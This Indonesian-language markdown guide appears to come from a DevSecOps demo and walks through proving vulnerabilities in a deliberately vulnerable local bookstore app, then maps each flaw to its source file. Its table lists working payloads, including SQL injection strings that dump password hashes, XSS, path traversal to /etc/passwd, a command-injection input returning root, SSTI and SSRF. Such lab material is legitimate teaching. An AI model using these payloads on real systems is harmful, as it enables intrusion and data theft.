# 05 — Cara Membuktikan Kerentanan di Aplikasi

Aplikasi: http://localhost:8000 (rentan) · http://localhost:8001 (fix) · akun `admin`/`admin123`, `budi`/`budi123`.
Semua langkah di bawah sudah diuji dan berhasil.

> Berlaku untuk port **8000** (`main`/`develop`). Di port **8001** (`fix/sql-injection`)
> no. 1, 3, 5, 7 (semua SQL Injection) sudah diperbaiki — lihat [03 §D7](03-flow-2-cicd-github-actions.md#d7-buktikan-fix-di-aplikasi-port-8001).

| # | Menu | Celah | Input / langkah | Hasil |
|---|---|---|---|---|
| 1 | Login | SQL Injection | Username `admin' --`, password bebas | Masuk sebagai admin |
| 2 | Login | Open Redirect | Buka `/login?next=https://example.com` lalu login | Diarahkan ke example.com |
| 3 | Catalog → Search | SQL Injection (UNION) | `' UNION SELECT id, username, password, 0, role FROM users --` | Username & hash password tampil sebagai buku |
| 4 | Catalog → Search | Reflected XSS | `<img src=x onerror=alert(1)>` | Popup alert |
| 5 | Book detail | SQL Injection (path) | Buka `/books/0 OR id=3` | Buku #3 tampil |
| 6 | Book detail → Write a review | Stored XSS | Comment `<img src=x onerror=alert(document.domain)>` | Alert muncul tiap halaman dibuka |
| 7 | Book detail → Write a review | SQL Injection (INSERT) | Comment `test'` | Error 500 |
| 8 | Profile (klik avatar) | IDOR | Login `budi`, buka `/profile?id=1` | Data pribadi admin terlihat |
| 9 | Import | XXE | Upload [files/xxe.xml](files/xxe.xml) | Judul buku berisi hostname server |
| 10 | Book Covers | Path Traversal | `/covers/download?file=../../../../etc/passwd` | Isi `/etc/passwd` |
| 11 | Book Covers → Upload | Unrestricted Upload | Upload file apa saja | Diterima tanpa validasi |
| 12 | Book Covers → Import from URL | SSRF | `http://core-java:8080/h2-console/` | Halaman internal ikut terambil |
| 13 | Admin → Server Connectivity Check | Command Injection | `127.0.0.1; id` | `uid=0(root)` |
| 14 | Admin → Welcome Message | SSTI | `{{7*7}}` | "Hello, 49!" |
| 15 | `POST /admin/import-config` | Unsafe YAML | (hanya terlihat di hasil SAST) | – |

### Hanya terlihat di hasil scan

| Temuan | Lokasi | Engine |
|---|---|---|
| Weak hash MD5 | `AuthController.md5()` | SAST |
| Log injection (log4j) | `BookController.search()` | SAST |
| Hardcoded password / secret | `AppSecrets.java`, `application.properties`, `app.py`, `.env`, `docker-compose.yml`, `infra/` | SAST + Secrets |
| Flask debug & bind 0.0.0.0 | `report-python/app.py` | SAST |
| Dependency ber-CVE | `pom.xml`, `requirements.txt` | SCA |
| Base image lama, run as root | `*/Dockerfile` | Container |
| Privileged, docker.sock, S3 public, SSH terbuka, RDS tanpa enkripsi | `docker-compose.yml`, `infra/` | IaC (KICS) |

### Peta celah → file kode (untuk menjawab pertanyaan penonton)

| Celah | File |
|---|---|
| SQLi login, Open Redirect, MD5 | `core-java/src/main/java/com/pustakaku/core/AuthController.java` |
| SQLi search & detail, log4j, false positive `sort` | `.../BookController.java` |
| SQLi INSERT review | `.../ReviewController.java` |
| IDOR | `.../ProfileController.java` |
| XXE | `.../ImportController.java` |
| XSS | `core-java/src/main/resources/templates/books.html`, `book.html` |
| Path Traversal, Upload, SSRF, Command Injection, SSTI, YAML | `report-python/app.py` |
